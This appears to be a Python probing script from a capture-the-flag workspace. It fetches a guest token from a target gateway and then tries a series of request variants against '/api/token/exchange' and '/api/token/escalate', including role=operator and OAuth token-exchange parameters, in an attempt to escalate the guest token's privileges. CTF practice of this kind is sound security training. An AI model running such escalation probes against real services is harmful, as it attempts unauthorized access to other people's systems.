#!/usr/bin/env python3
"""Probe the discovered /api/token/exchange endpoint (and /api/token/escalate)."""
import sys, json, time, urllib.request, urllib.error, base64
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def req(method, path, obj=None, data=None, headers=None):
    h = {"user-agent": gw.UA}
    if obj is not None:
        data = json.dumps(obj).encode(); h["content-type"] = "application/json"
    if headers: h.update(headers)
    r = urllib.request.Request(gw.BASE + path, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()

def show(tag, st, hd, b, n=400):
    allow = hd.get("Allow", "")
    print(f"{tag} -> {st} {('Allow:'+allow) if allow else ''} {b[:n]!r}", flush=True)

def main():
    # connectivity pre-check
    try:
        st, hd, b = req("GET", "/")
        print("connectivity GET / ->", st, len(b), flush=True)
    except Exception as e:
        print("NOT REACHABLE:", e, flush=True); return
    time.sleep(1.0)
    # fresh guest token
    st, hd, b = req("POST", "/api/session", {})
    tok = json.loads(b)["guest_token"]
    print("guest token:", tok, flush=True)
    time.sleep(1.0)

    st, hd, b = req("OPTIONS", "/api/token/exchange")
    show("OPTIONS exchange", st, hd, b)
    time.sleep(1.0)

    trials = [
        ("POST exchange {}", "POST", "/api/token/exchange", {}, None),
        ("POST exchange guest_token", "POST", "/api/token/exchange", {"guest_token": tok}, None),
        ("POST exchange token", "POST", "/api/token/exchange", {"token": tok}, None),
        ("POST exchange access_token", "POST", "/api/token/exchange", {"access_token": tok}, None),
        ("POST exchange subject_token", "POST", "/api/token/exchange", {"subject_token": tok}, None),
        ("POST exchange refresh_token", "POST", "/api/token/exchange", {"refresh_token": tok}, None),
        ("POST exchange id_token", "POST", "/api/token/exchange", {"id_token": tok}, None),
        ("POST exchange typ=operator", "POST", "/api/token/exchange", {"typ": "operator", "guest_token": tok}, None),
        ("POST exchange role=operator", "POST", "/api/token/exchange", {"role": "operator", "guest_token": tok}, None),
        ("POST exchange grant_type", "POST", "/api/token/exchange",
         {"grant_type": "urn:ietf:params:oauth:grant-type:token-exchange", "subject_token": tok,
          "subject_token_type": "urn:ietf:params:oauth:token-type:access_token"}, None),
        ("POST exchange form", "POST", "/api/token/exchange", None,
         ("guest_token=" + tok).encode()),
        ("GET exchange ?guest_token", "GET", "/api/token/exchange?guest_token=" + tok, None, None),
        ("GET exchange ?token", "GET", "/api/token/exchange?token=" + tok, None, None),
    ]
    for tag, m, p, obj, data in trials:
        hdrs = {}
        if data is not None:
            hdrs["content-type"] = "application/x-www-form-urlencoded"
        st, hd, b = req(m, p, obj=obj, data=data, headers=hdrs)
        show(tag, st, hd, b)
        time.sleep(1.2)

    print("--- escalate ---", flush=True)
    for tag, m, p, obj in [
        ("POST escalate {}", "POST", "/api/token/escalate", {}),
        ("POST escalate guest_token", "POST", "/api/token/escalate", {"guest_token": tok}),
        ("OPTIONS escalate", "OPTIONS", "/api/token/escalate", None),
    ]:
        try:
            st, hd, b = req(m, p, obj=obj)
            show(tag, st, hd, b)
        except Exception as e:
            print(tag, "EXC", e, flush=True)
        time.sleep(1.5)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
